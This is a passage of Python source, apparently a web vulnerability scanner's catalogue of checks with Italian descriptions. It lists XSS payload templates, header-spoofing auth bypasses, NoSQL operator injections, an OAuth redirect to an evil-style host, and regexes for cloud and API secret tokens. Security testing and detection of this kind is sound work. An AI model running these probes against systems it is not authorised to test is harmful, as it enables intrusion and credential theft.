    v("Reflected XSS via audio src", "GET", "{target}{endpoint}?{param}=<audio src=" + MARK + " onerror=" + MARK + ">", "body_contains", MARK, MARK, "XSS via audio onerror.", risk=4, conf=3),
    v("Reflected XSS via source srcset", "GET", "{target}{endpoint}?{param}=<source srcset=" + MARK + ">", "body_contains", MARK, MARK, "XSS via source srcset.", risk=4, conf=3),
    v("Reflected XSS via base href", "GET", "{target}{endpoint}?{param}=<base href=" + MARK + ">", "body_contains", MARK, MARK, "XSS via base href.", risk=4, conf=3),
    v("Reflected XSS via form action", "GET", "{target}{endpoint}?{param}=<form action=" + MARK + ">", "body_contains", MARK, MARK, "XSS via form action.", risk=4, conf=3),
    v("Reflected XSS via button formaction", "GET", "{target}{endpoint}?{param}=<button formaction=" + MARK + ">", "body_contains", MARK, MARK, "XSS via button formaction.", risk=4, conf=3),
    v("Reflected XSS via input formaction", "GET", "{target}{endpoint}?{param}=<input formaction=" + MARK + ">", "body_contains", MARK, MARK, "XSS via input formaction.", risk=4, conf=3),
    v("Reflected XSS via details ontoggle", "GET", "{target}{endpoint}?{param}=<details ontoggle=" + MARK + ">", "body_contains", MARK, MARK, "XSS via details ontoggle.", risk=4, conf=3),
    v("Reflected XSS via marquee onstart", "GET", "{target}{endpoint}?{param}=<marquee onstart=" + MARK + ">", "body_contains", MARK, MARK, "XSS via marquee onstart.", risk=4, conf=3),
    v("Reflected XSS via isindex action", "GET", "{target}{endpoint}?{param}=<isindex action=" + MARK + ">", "body_contains", MARK, MARK, "XSS via isindex action.", risk=4, conf=3),
    v("Reflected XSS via noscript", "GET", "{target}{endpoint}?{param}=<noscript><p title=\"</noscript><img src=x onerror=" + MARK + ">\">", "body_contains", MARK, MARK, "XSS via noscript breakout.", risk=4, conf=3),
    v("Reflected XSS via math", "GET", "{target}{endpoint}?{param}=<math><mtext><table><mglyph src=x onerror=" + MARK + ">", "body_contains", MARK, MARK, "XSS via math mtext.", risk=4, conf=3),
]

WAVE2["xss_stored"] = [
    v("Stored XSS in review comment", "POST", "{target}{endpoint}", "body_contains", MTAG, MTAG, "Marcatore in recensione.", risk=4, conf=4),
    v("Stored XSS in forum signature", "POST", "{target}{endpoint}", "body_contains", MTAG, MTAG, "Marcatore in firma forum.", risk=4, conf=4),
    v("Stored XSS in guestbook", "POST", "{target}{endpoint}", "body_contains", MTAG, MTAG, "Marcatore in guestbook.", risk=4, conf=4),
    v("Stored XSS in wiki page", "POST", "{target}{endpoint}", "body_contains", MTAG, MTAG, "Marcatore in pagina wiki.", risk=4, conf=4),
    v("Stored XSS in CMS article", "POST", "{target}{endpoint}", "body_contains", MTAG, MTAG, "Marcatore in articolo CMS.", risk=4, conf=4),
    v("Stored XSS in blog comment", "POST", "{target}{endpoint}", "body_contains", MTAG, MTAG, "Marcatore in commento blog.", risk=4, conf=4),
    v("Stored XSS in product review", "POST", "{target}{endpoint}", "body_contains", MTAG, MTAG, "Marcatore in recensione prodotto.", risk=4, conf=4),
    v("Stored XSS in helpdesk ticket", "POST", "{target}{endpoint}", "body_contains", MTAG, MTAG, "Marcatore in ticket helpdesk.", risk=4, conf=4),
    v("Stored XSS in CRM note", "POST", "{target}{endpoint}", "body_contains", MTAG, MTAG, "Marcatore in nota CRM.", risk=4, conf=4),
    v("Stored XSS in issue tracker", "POST", "{target}{endpoint}", "body_contains", MTAG, MTAG, "Marcatore in issue tracker.", risk=4, conf=4),
    v("Stored XSS in wiki attachment", "POST", "{target}{endpoint}", "body_contains", MTAG, MTAG, "Marcatore in allegato wiki.", risk=4, conf=4),
    v("Stored XSS in email template", "POST", "{target}{endpoint}", "body_contains", MTAG, MTAG, "Marcatore in template email.", risk=4, conf=4),
    v("Stored XSS in notification template", "POST", "{target}{endpoint}", "body_contains", MTAG, MTAG, "Marcatore in template notifica.", risk=4, conf=4),
    v("Stored XSS in report template", "POST", "{target}{endpoint}", "body_contains", MTAG, MTAG, "Marcatore in template report.", risk=4, conf=4),
    v("Stored XSS in dashboard widget", "POST", "{target}{endpoint}", "body_contains", MTAG, MTAG, "Marcatore in widget dashboard.", risk=4, conf=4),
]

WAVE2["idor"] = [
    v("IDOR via cookie user id", "GET", "{target}{endpoint}", "body_contains", MARK, MARK, "IDOR tramite user id nel cookie.", risk=4, conf=4),
    v("IDOR via header user id", "GET", "{target}{endpoint}", "body_contains", MARK, MARK, "IDOR tramite user id nell'header.", risk=4, conf=4),
    v("IDOR via JWT sub claim", "GET", "{target}{endpoint}", "body_contains", MARK, MARK, "IDOR tramite sub claim JWT.", risk=4, conf=4),
    v("IDOR via session token", "GET", "{target}{endpoint}", "body_contains", MARK, MARK, "IDOR tramite token di sessione.", risk=4, conf=4),
    v("IDOR via API key", "GET", "{target}{endpoint}", "body_contains", MARK, MARK, "IDOR tramite API key.", risk=4, conf=4),
    v("IDOR via OAuth token", "GET", "{target}{endpoint}", "body_contains", MARK, MARK, "IDOR tramite token OAuth.", risk=4, conf=4),
    v("IDOR via Basic auth", "GET", "{target}{endpoint}", "body_contains", MARK, MARK, "IDOR tramite Basic auth.", risk=4, conf=4),
    v("IDOR via SAML assertion", "GET", "{target}{endpoint}", "body_contains", MARK, MARK, "IDOR tramite SAML assertion.", risk=4, conf=4),
    v("IDOR via Kerberos ticket", "GET", "{target}{endpoint}", "body_contains", MARK, MARK, "IDOR tramite ticket Kerberos.", risk=4, conf=4),
    v("IDOR via mTLS cert", "GET", "{target}{endpoint}", "body_contains", MARK, MARK, "IDOR tramite certificato mTLS.", risk=4, conf=4),
    v("IDOR via IP allowlist", "GET", "{target}{endpoint}", "body_contains", MARK, MARK, "IDOR tramite allowlist IP.", risk=4, conf=4),
    v("IDOR via geolocation", "GET", "{target}{endpoint}", "body_contains", MARK, MARK, "IDOR tramite geolocalizzazione.", risk=4, conf=4),
    v("IDOR via device fingerprint", "GET", "{target}{endpoint}", "body_contains", MARK, MARK, "IDOR tramite fingerprint dispositivo.", risk=4, conf=4),
    v("IDOR via user agent", "GET", "{target}{endpoint}", "body_contains", MARK, MARK, "IDOR tramite User-Agent.", risk=4, conf=4),
    v("IDOR via accept language", "GET", "{target}{endpoint}", "body_contains", MARK, MARK, "IDOR tramite Accept-Language.", risk=4, conf=4),
]

WAVE2["auth_bypass"] = [
    v("Auth bypass via X-Original-URL", "GET", "{target}{endpoint}", "status_code", "200", "200", "Bypass via X-Original-URL.", risk=5, conf=4),
    v("Auth bypass via X-Rewrite-URL", "GET", "{target}{endpoint}", "status_code", "200", "200", "Bypass via X-Rewrite-URL.", risk=5, conf=4),
    v("Auth bypass via X-Forwarded-For 127.0.0.1", "GET", "{target}{endpoint}", "status_code", "200", "200", "Bypass via XFF localhost.", risk=5, conf=4),
    v("Auth bypass via X-Real-IP 127.0.0.1", "GET", "{target}{endpoint}", "status_code", "200", "200", "Bypass via X-Real-IP localhost.", risk=5, conf=4),
    v("Auth bypass via Host 127.0.0.1", "GET", "{target}{endpoint}", "status_code", "200", "200", "Bypass via Host localhost.", risk=5, conf=4),
    v("Auth bypass via Client-IP 127.0.0.1", "GET", "{target}{endpoint}", "status_code", "200", "200", "Bypass via Client-IP localhost.", risk=5, conf=4),
    v("Auth bypass via True-Client-IP 127.0.0.1", "GET", "{target}{endpoint}", "status_code", "200", "200", "Bypass via True-Client-IP localhost.", risk=5, conf=4),
    v("Auth bypass via X-Cluster-Client-IP 127.0.0.1", "GET", "{target}{endpoint}", "status_code", "200", "200", "Bypass via X-Cluster-Client-IP localhost.", risk=5, conf=4),
    v("Auth bypass via X-Forwarded-Host internal", "GET", "{target}{endpoint}", "status_code", "200", "200", "Bypass via X-Forwarded-Host internal.", risk=5, conf=4),
    v("Auth bypass via X-Forwarded-Server internal", "GET", "{target}{endpoint}", "status_code", "200", "200", "Bypass via X-Forwarded-Server internal.", risk=5, conf=4),
    v("Auth bypass via X-Forwarded-Proto https", "GET", "{target}{endpoint}", "status_code", "200", "200", "Bypass via X-Forwarded-Proto https.", risk=5, conf=4),
    v("Auth bypass via X-Forwarded-Port 443", "GET", "{target}{endpoint}", "status_code", "200", "200", "Bypass via X-Forwarded-Port 443.", risk=5, conf=4),
    v("Auth bypass via X-Forwarded-Prefix", "GET", "{target}{endpoint}", "status_code", "200", "200", "Bypass via X-Forwarded-Prefix.", risk=5, conf=4),
    v("Auth bypass via X-Forwarded-Path", "GET", "{target}{endpoint}", "status_code", "200", "200", "Bypass via X-Forwarded-Path.", risk=5, conf=4),
    v("Auth bypass via X-Original-URL path traversal", "GET", "{target}{endpoint}", "status_code", "200", "200", "Bypass via X-Original-URL traversal.", risk=5, conf=4),
]

WAVE2["csrf"] = [

    v("CSRF via POST with empty token", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Token vuoto accettato.", risk=5, conf=4),
    v("CSRF via POST with null token", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Token null accettato.", risk=5, conf=4),
    v("CSRF via POST with invalid token", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Token invalido accettato.", risk=5, conf=4),
    v("CSRF via POST with expired token", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Token scaduto accettato.", risk=5, conf=4),
    v("CSRF via POST with reused token", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Token riutilizzato accettato.", risk=5, conf=4),
    v("CSRF via POST with token from another session", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Token di altra sessione accettato.", risk=5, conf=4),
    v("CSRF via POST with token from another user", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Token di altro utente accettato.", risk=5, conf=4),
    v("CSRF via POST with forged token", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Token forgiato accettato.", risk=5, conf=4),
    v("CSRF via POST with token in cookie only", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Token solo in cookie accettato.", risk=5, conf=4),
    v("CSRF via POST with token in header only", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Token solo in header accettato.", risk=5, conf=4),
    v("CSRF via POST with token in body only", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Token solo in body accettato.", risk=5, conf=4),
    v("CSRF via POST with token in query", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Token in query accettato.", risk=5, conf=4),
    v("CSRF via POST with token in fragment", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Token in fragment accettato.", risk=5, conf=4),
    v("CSRF via POST with no token but SameSite cookie", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Nessun token ma cookie SameSite.", risk=4, conf=3),
]

WAVE2["dom_xss"] = [
    v("DOM XSS via location.search", "GET", "{target}{endpoint}?q=" + MARK, "dom_event_observed", "console:" + MARK, MARK + " console", "Sink da location.search.", exec_kind="browser", browser=browser_nav("{target}{endpoint}?q=" + MARK)),
    v("DOM XSS via location.hash", "GET", "{target}{endpoint}#" + MARK, "dom_event_observed", "console:" + MARK, MARK + " console", "Sink da location.hash.", exec_kind="browser", browser=browser_nav("{target}{endpoint}#" + MARK)),
    v("DOM XSS via document.referrer", "GET", "{target}{endpoint}", "dom_event_observed", "console:" + MARK, MARK + " console", "Sink da document.referrer.", exec_kind="browser", browser=browser_nav("{target}{endpoint}")),
    v("DOM XSS via window.name", "GET", "{target}{endpoint}", "dom_event_observed", "console:" + MARK, MARK + " console", "Sink da window.name.", exec_kind="browser", browser=browser_nav("{target}{endpoint}")),
    v("DOM XSS via postMessage data", "GET", "{target}{endpoint}", "dom_event_observed", "console:" + MARK, MARK + " console", "Sink da postMessage data.", exec_kind="browser", browser=browser_nav("{target}{endpoint}")),
    v("DOM XSS via localStorage", "GET", "{target}{endpoint}", "dom_event_observed", "console:" + MARK, MARK + " console", "Sink da localStorage.", exec_kind="browser", browser=browser_nav("{target}{endpoint}")),
    v("DOM XSS via sessionStorage", "GET", "{target}{endpoint}", "dom_event_observed", "console:" + MARK, MARK + " console", "Sink da sessionStorage.", exec_kind="browser", browser=browser_nav("{target}{endpoint}")),
    v("DOM XSS via cookie", "GET", "{target}{endpoint}", "dom_event_observed", "console:" + MARK, MARK + " console", "Sink da cookie.", exec_kind="browser", browser=browser_nav("{target}{endpoint}")),
    v("DOM XSS via URL fragment", "GET", "{target}{endpoint}#" + MARK, "dom_event_observed", "console:" + MARK, MARK + " console", "Sink da frammento URL.", exec_kind="browser", browser=browser_nav("{target}{endpoint}#" + MARK)),
    v("DOM XSS via path", "GET", "{target}{endpoint}/" + MARK, "dom_event_observed", "console:" + MARK, MARK + " console", "Sink da path URL.", exec_kind="browser", browser=browser_nav("{target}{endpoint}/" + MARK)),
    v("DOM XSS via query param", "GET", "{target}{endpoint}?x=" + MARK, "dom_event_observed", "console:" + MARK, MARK + " console", "Sink da query param.", exec_kind="browser", browser=browser_nav("{target}{endpoint}?x=" + MARK)),
    v("DOM XSS via form input", "GET", "{target}{endpoint}", "dom_event_observed", "console:" + MARK, MARK + " console", "Sink da input form.", exec_kind="browser", browser=browser_nav("{target}{endpoint}")),
    v("DOM XSS via AJAX response", "GET", "{target}{endpoint}", "dom_event_observed", "console:" + MARK, MARK + " console", "Sink da risposta AJAX.", exec_kind="browser", browser=browser_nav("{target}{endpoint}")),
    v("DOM XSS via WebSocket message", "GET", "{target}{endpoint}", "dom_event_observed", "console:" + MARK, MARK + " console", "Sink da messaggio WebSocket.", exec_kind="browser", browser=browser_nav("{target}{endpoint}")),
    v("DOM XSS via FileReader", "GET", "{target}{endpoint}", "dom_event_observed", "console:" + MARK, MARK + " console", "Sink da FileReader.", exec_kind="browser", browser=browser_nav("{target}{endpoint}")),
]

WAVE2["nosql_injection"] = [
    v("NoSQL $ne on password", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "NoSQL $ne su password.", risk=5, conf=4),
    v("NoSQL $gt on age", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "NoSQL $gt su age.", risk=4, conf=3),
    v("NoSQL $lt on price", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "NoSQL $lt su price.", risk=4, conf=3),
    v("NoSQL $regex on email", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "NoSQL $regex su email.", risk=4, conf=3),
    v("NoSQL $exists on field", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "NoSQL $exists su campo.", risk=4, conf=3),
    v("NoSQL $type on field", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "NoSQL $type su campo.", risk=4, conf=3),
    v("NoSQL $size on array", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "NoSQL $size su array.", risk=4, conf=3),
    v("NoSQL $all on array", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "NoSQL $all su array.", risk=4, conf=3),
    v("NoSQL $elemMatch on array", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "NoSQL $elemMatch su array.", risk=4, conf=3),
    v("NoSQL $mod on field", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "NoSQL $mod su campo.", risk=4, conf=3),
    v("NoSQL $text search", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "NoSQL $text search.", risk=4, conf=3),
    v("NoSQL $where sleep", "POST", "{target}{endpoint}", "time_based_anomaly", "la risposta ritarda di almeno 4 secondi rispetto al baseline", "", "NoSQL $where con sleep.", risk=5, conf=3),
    v("NoSQL $function", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "NoSQL $function.", risk=5, conf=3),
    v("NoSQL $accumulator", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "NoSQL $accumulator.", risk=5, conf=3),
    v("NoSQL $lookup", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "NoSQL $lookup.", risk=4, conf=3),
]

WAVE2["subdomain_takeover"] = [
    v("Heroku takeover via CNAME", "GET", "{target}", "body_contains", "No apps deployed", "No apps deployed", "Heroku CNAME non rivendicato.", risk=4, conf=3),
    v("Azure takeover via CNAME", "GET", "{target}", "body_contains", "Error 404 Web app", "Error 404 Web app", "Azure CNAME non rivendicato.", risk=4, conf=3),
    v("AWS S3 takeover via CNAME", "GET", "{target}", "body_contains", "NoSuchBucket", "NoSuchBucket", "S3 CNAME non rivendicato.", risk=4, conf=3),
    v("GitHub Pages takeover via CNAME", "GET", "{target}", "body_contains", "GitHub Pages site here", "GitHub Pages site here", "GitHub Pages CNAME non rivendicato.", risk=4, conf=3),
    v("Shopify takeover via CNAME", "GET", "{target}", "body_contains", "Sorry this shop", "Sorry this shop", "Shopify CNAME non rivendicato.", risk=4, conf=3),
    v("Tumblr takeover via CNAME", "GET", "{target}", "body_contains", "There is nothing here", "There is nothing here", "Tumblr CNAME non rivendicato.", risk=4, conf=3),
    v("WordPress takeover via CNAME", "GET", "{target}", "body_contains", "Do you want to register", "Do you want to register", "WordPress CNAME non rivendicato.", risk=4, conf=3),
    v("Ghost takeover via CNAME", "GET", "{target}", "body_contains", "The thing you were looking", "The thing you were looking", "Ghost CNAME non rivendicato.", risk=4, conf=3),
    v("Pantheon takeover via CNAME", "GET", "{target}", "body_contains", "The gods are wise", "The gods are wise", "Pantheon CNAME non rivendicato.", risk=4, conf=3),
    v("Fly.io takeover via CNAME", "GET", "{target}", "body_contains", "404 Not Found", "404 Not Found", "Fly.io CNAME non rivendicato.", risk=4, conf=3),
    v("Netlify takeover via CNAME", "GET", "{target}", "body_contains", "Not Found Request ID", "Not Found Request ID", "Netlify CNAME non rivendicato.", risk=4, conf=3),
    v("Vercel takeover via CNAME", "GET", "{target}", "body_contains", "deployment could not be found", "deployment could not be found", "Vercel CNAME non rivendicato.", risk=4, conf=3),
    v("CloudFront takeover via CNAME", "GET", "{target}", "body_contains", "request could not be satisfied", "request could not be satisfied", "CloudFront CNAME non rivendicato.", risk=4, conf=3),
    v("Fastly takeover via CNAME", "GET", "{target}", "body_contains", "Fastly error unknown domain", "Fastly error unknown domain", "Fastly CNAME non rivendicato.", risk=4, conf=3),
    v("Surge takeover via CNAME", "GET", "{target}", "body_contains", "project not found", "project not found", "Surge CNAME non rivendicato.", risk=4, conf=3),
]

WAVE2["cloud_key_exposure"] = [
    v("AWS secret access key", "GET", "{target}{endpoint}", "body_regex", r"(?i)aws_secret_access_key\s*=\s*[A-Za-z0-9/+=]{40}", "aws_secret_access_key = wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY", "AWS secret access key.", risk=5, conf=4),
    v("GCP service account key", "GET", "{target}{endpoint}", "body_regex", r"\"type\"\s*:\s*\"service_account\"", "\"type\": \"service_account\"", "GCP service account key.", risk=5, conf=4),
    v("Azure client secret", "GET", "{target}{endpoint}", "body_regex", r"(?i)client_secret\s*=\s*[A-Za-z0-9~._-]{30,}", "client_secret = abc123~secretvaluewithenoughlength12345", "Azure client secret.", risk=5, conf=4),
    v("GitHub OAuth token", "GET", "{target}{endpoint}", "body_regex", r"gho_[A-Za-z0-9]{36}", "gho_" + "a"*36, "GitHub OAuth token.", risk=5, conf=4),
    v("GitLab personal access token", "GET", "{target}{endpoint}", "body_regex", r"glpat-[A-Za-z0-9_-]{20}", "glpat-" + "a"*20, "GitLab PAT.", risk=5, conf=4),
    v("Slack webhook URL", "GET", "{target}{endpoint}", "body_regex", r"https://hooks\.slack\.com/services/T[A-Z0-9]+/B[A-Z0-9]+/[A-Za-z0-9]+", "https://hooks.slack.com/services/T00000000/B00000000/XXXXXXXXXXXXXXXXXXXXXXXX", "Slack webhook URL.", risk=5, conf=4),
    v("Stripe publishable key", "GET", "{target}{endpoint}", "body_regex", r"pk_live_[0-9a-zA-Z]{24}", "pk_live_" + "a"*24, "Stripe publishable key.", risk=4, conf=3),
    v("Twilio account SID", "GET", "{target}{endpoint}", "body_regex", r"AC[0-9a-fA-F]{32}", "AC" + "a"*32, "Twilio account SID.", risk=5, conf=4),
    v("SendGrid API key full", "GET", "{target}{endpoint}", "body_regex", r"SG\.[A-Za-z0-9_-]{22}\.[A-Za-z0-9_-]{43}", "SG." + "a"*22 + "." + "b"*43, "SendGrid API key.", risk=5, conf=4),
    v("Mailgun API key", "GET", "{target}{endpoint}", "body_regex", r"key-[0-9a-f]{32}", "key-" + "a"*32, "Mailgun API key.", risk=5, conf=4),
    v("Firebase API key", "GET", "{target}{endpoint}", "body_regex", r"AIza[0-9A-Za-z_-]{35}", "AIza" + "a"*35, "Firebase API key.", risk=4, conf=3),
    v("Heroku API key", "GET", "{target}{endpoint}", "body_regex", r"[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}", "12345678-1234-1234-1234-123456789abc", "Heroku API key (UUID).", risk=5, conf=3),
    v("DigitalOcean token", "GET", "{target}{endpoint}", "body_regex", r"dop_v1_[0-9a-f]{64}", "dop_v1_" + "a"*64, "DigitalOcean token.", risk=5, conf=4),
    v("NPM token", "GET", "{target}{endpoint}", "body_regex", r"npm_[A-Za-z0-9]{36}", "npm_" + "a"*36, "NPM token.", risk=5, conf=4),
    v("PyPI token", "GET", "{target}{endpoint}", "body_regex", r"pypi-[A-Za-z0-9_-]{50,}", "pypi-" + "a"*50, "PyPI token.", risk=5, conf=4),
]

WAVE2["vulnerable_dependency"] = [
    v("Outdated jQuery 1.x", "GET", "{target}{endpoint}", "body_regex", r"jQuery v1\.[0-9]+\.[0-9]+", "jQuery v1.12.4", "jQuery 1.x vecchio.", risk=3, conf=3),
    v("Outdated jQuery 2.x", "GET", "{target}{endpoint}", "body_regex", r"jQuery v2\.[0-9]+\.[0-9]+", "jQuery v2.2.4", "jQuery 2.x vecchio.", risk=3, conf=3),
    v("Outdated jQuery 3.0-3.4", "GET", "{target}{endpoint}", "body_regex", r"jQuery v3\.[0-4]\.[0-9]+", "jQuery v3.4.1", "jQuery 3.0-3.4 vecchio.", risk=3, conf=3),
    v("Outdated Bootstrap 3", "GET", "{target}{endpoint}", "body_regex", r"Bootstrap v3\.[0-9]+\.[0-9]+", "Bootstrap v3.3.7", "Bootstrap 3 vecchio.", risk=3, conf=3),
    v("Outdated Bootstrap 4", "GET", "{target}{endpoint}", "body_regex", r"Bootstrap v4\.[0-5]\.[0-9]+", "Bootstrap v4.3.1", "Bootstrap 4 vecchio.", risk=3, conf=3),
    v("Outdated Angular 1.x", "GET", "{target}{endpoint}", "body_regex", r"angular\.version.*1\.[0-7]\.[0-9]+", "angular.version 1.7.9", "Angular 1.x vecchio.", risk=4, conf=3),
    v("Outdated Vue 2.x", "GET", "{target}{endpoint}", "body_regex", r"Vue\.config|vue@2\.[0-6]\.[0-9]+", "vue@2.6.14", "Vue 2 vecchio.", risk=3, conf=3),
    v("Outdated React 16", "GET", "{target}{endpoint}", "body_regex", r"react[/@]16\.[0-9]+\.[0-9]+", "react/16.14.0", "React 16 vecchio.", risk=3, conf=3),
    v("Outdated Lodash 4.17.0-4.17.20", "GET", "{target}{endpoint}", "body_regex", r"lodash[/@]4\.17\.(?:[0-9]|1[0-9]|20)\b", "lodash/4.17.15", "Lodash vecchio.", risk=4, conf=3),
    v("Outdated moment.js", "GET", "{target}{endpoint}", "body_regex", r"moment[@/]2\.(?:[0-9]|1[0-9])\.", "moment/2.18.1", "moment.js vecchio.", risk=2, conf=3),
    v("Outdated Express 4", "GET", "{target}{endpoint}", "body_regex", r"Express/4\.(?:[0-9]|1[0-6])\.", "Express/4.16.0", "Express 4 vecchio.", risk=3, conf=3),
    v("Outdated OpenSSL 1.0", "GET", "{target}{endpoint}", "header_present", "Server: regex:OpenSSL/1\\.0\\.", "Server: OpenSSL/1.0.2", "OpenSSL 1.0 vecchio.", risk=4, conf=3),
    v("Outdated PHP 5", "GET", "{target}{endpoint}", "header_present", "X-Powered-By: regex:PHP/5\\.", "X-Powered-By: PHP/5.6.40", "PHP 5 vecchio.", risk=4, conf=3),
    v("Outdated Apache 2.4.0-2.4.49", "GET", "{target}{endpoint}", "header_present", "Server: regex:Apache/2\\.4\\.([0-9]|[1-4][0-9])", "Server: Apache/2.4.29", "Apache vecchio.", risk=3, conf=3),
    v("Known vulnerable bundle jQuery 1.7.1", "GET", "{target}{endpoint}", "body_contains", "jquery-1.7.1.min", "jquery-1.7.1.min", "Bundle con versione vulnerabile.", risk=3, conf=3),
]

WAVE2["parameter_pollution"] = [
    v("HPP on WAF bypass", "GET", "{target}{endpoint}?{param}=safe&{param}=" + MARK, "body_contains", MARK, MARK, "HPP per bypass WAF.", risk=4, conf=3),
    v("HPP on auth role", "GET", "{target}{endpoint}?role=user&role=admin", "body_contains", "admin", "admin", "HPP su ruolo.", risk=5, conf=4),
    v("HPP on price", "POST", "{target}{endpoint}", "diff_between_requests", "il prezzo finale riflette il valore della seconda occorrenza", "", "HPP su prezzo.", risk=4, conf=3),
    v("HPP on email", "POST", "{target}{endpoint}", "diff_between_requests", "la mail di recupero viene inviata al secondo indirizzo", "", "HPP su email.", risk=4, conf=3),
    v("HPP on array vs scalar", "GET", "{target}{endpoint}?{param}[]=" + MARK, "body_contains", MARK, MARK, "HPP array vs scalar.", risk=4, conf=3),
    v("HPP on cookie", "GET", "{target}{endpoint}", "body_contains", MARK, MARK, "HPP su cookie.", risk=4, conf=3),
    v("HPP on JSON duplicate keys", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "HPP su chiavi JSON duplicate.", risk=4, conf=3),
    v("HPP on semicolon matrix param", "GET", "{target}{endpoint};{param}=" + MARK, "body_contains", MARK, MARK, "HPP via semicolon.", risk=4, conf=3),
    v("HPP on rate limit", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "HPP per bypass rate limit.", risk=3, conf=3),
    v("HPP on fragment", "GET", "{target}{endpoint}#{param}=" + MARK, "body_contains", MARK, MARK, "HPP via fragment.", risk=3, conf=3),
]

WAVE2["oauth_misconfig"] = [
    v("OAuth missing state", "GET", "{target}{endpoint}?redirect_uri=" + MARK, "diff_between_requests", "il callback completato senza state viene accettato", "", "OAuth senza state.", risk=5, conf=4),
    v("OAuth predictable state", "GET", "{target}{endpoint}?state=1", "body_contains", MARK, MARK, "State prevedibile.", risk=4, conf=3),
    v("OAuth redirect_uri path traversal", "GET", "{target}{endpoint}?redirect_uri=../" + MARK, "body_contains", MARK, MARK, "Redirect_uri path traversal.", risk=4, conf=4),
    v("OAuth redirect_uri suffix bypass", "GET", "{target}{endpoint}?redirect_uri=https://evil-" + MARK + ".example.com", "body_contains", MARK, MARK, "Redirect_uri suffix bypass.", risk=4, conf=3),
    v("OAuth implicit flow token leak", "GET", "{target}{endpoint}#access_token=" + MARK, "body_contains", MARK, MARK, "Token in fragment.", risk=4, conf=4),
    v("OAuth code interception", "GET", "{target}{endpoint}?code=" + MARK, "diff_between_requests", "il codice viene inviato all'URI di redirect manomesso", "", "Intercettazione codice.", risk=5, conf=4),
    v("OAuth client secret in SPA", "GET", "{target}{endpoint}", "body_contains", "client_secret", "client_secret", "Client secret in SPA.", risk=4, conf=4),
    v("OAuth PKCE downgrade", "GET", "{target}{endpoint}?code_verifier=" + MARK, "body_contains", MARK, MARK, "PKCE downgrade.", risk=5, conf=4),
    v("OAuth scope escalation", "POST", "{target}{endpoint}", "body_contains", "admin", "admin", "Scope escalation.", risk=5, conf=4),
    v("OAuth refresh token reuse", "POST", "{target}{endpoint}", "status_code", "200", "200", "Refresh token riutilizzabile.", risk=4, conf=3),
    v("OAuth dynamic client registration", "POST", "{target}{endpoint}", "body_contains", "client_id", "client_id", "Registrazione client dinamica.", risk=4, conf=4),
    v("OAuth JWT alg confusion", "GET", "{target}{endpoint}?id_token=" + MARK, "body_contains", MARK, MARK, "Confusione alg JWT.", risk=5, conf=4),
]

WAVE2["session_fixation"] = [
    v("Session id in URL", "GET", "{target}{endpoint}?sid=" + MARK, "header_present", "Set-Cookie: " + MARK, "Set-Cookie: " + MARK, "Session id in URL.", risk=4, conf=4),
    v("Session not rotated on login", "POST", "{target}{endpoint}", "diff_between_requests", "il valore del cookie prima e dopo il login resta identico", "", "Sessione non ruotata.", risk=5, conf=4),
    v("Session trusted before login", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Sessione fidata prima del login.", risk=4, conf=4),
    v("Session leaked in Referer", "GET", "{target}{endpoint}?sid=" + MARK, "body_contains", MARK, MARK, "Session id in Referer.", risk=3, conf=3),
    v("Session not invalidated on logout", "GET", "{target}{endpoint}?sid=" + MARK, "diff_between_requests", "il cookie usato prima del logout e ancora accettato dopo", "", "Sessione non invalidata.", risk=5, conf=4),
    v("Session fixation via subdomain cookie", "GET", "{target}{endpoint}", "header_present", "Set-Cookie: " + MARK + "; Domain=.example.com", "Set-Cookie: " + MARK + "; Domain=.example.com", "Fissazione cross-subdomain.", risk=4, conf=4),
    v("Session id predictable", "GET", "{target}{endpoint}?sid=1001", "body_contains", MARK, MARK, "Session id prevedibile.", risk=4, conf=4),
    v("Concurrent session not limited", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Sessioni concorrenti non limitate.", risk=3, conf=3),
    v("Session id in hidden form field", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Session id in campo hidden.", risk=4, conf=3),
    v("Session cookie without Secure", "GET", "{target}{endpoint}", "header_present", "Set-Cookie: session=" + MARK, "Set-Cookie: session=" + MARK, "Cookie senza Secure.", risk=3, conf=3),
]

WAVE2["dom_clobbering"] = [
    v("Form clobbers document.cookie", "GET", "{target}{endpoint}?name=document&id=cookie", "dom_event_observed", "dom_mutation:document", "document cookie", "Form clobbers cookie.", exec_kind="browser", browser=browser_nav("{target}{endpoint}?name=document&id=cookie")),
    v("Form clobbers getElementById", "GET", "{target}{endpoint}?id=" + MARK, "dom_event_observed", "dom_mutation:" + MARK, MARK, "Form clobbers getElementById.", exec_kind="browser", browser=browser_nav("{target}{endpoint}?id=" + MARK)),
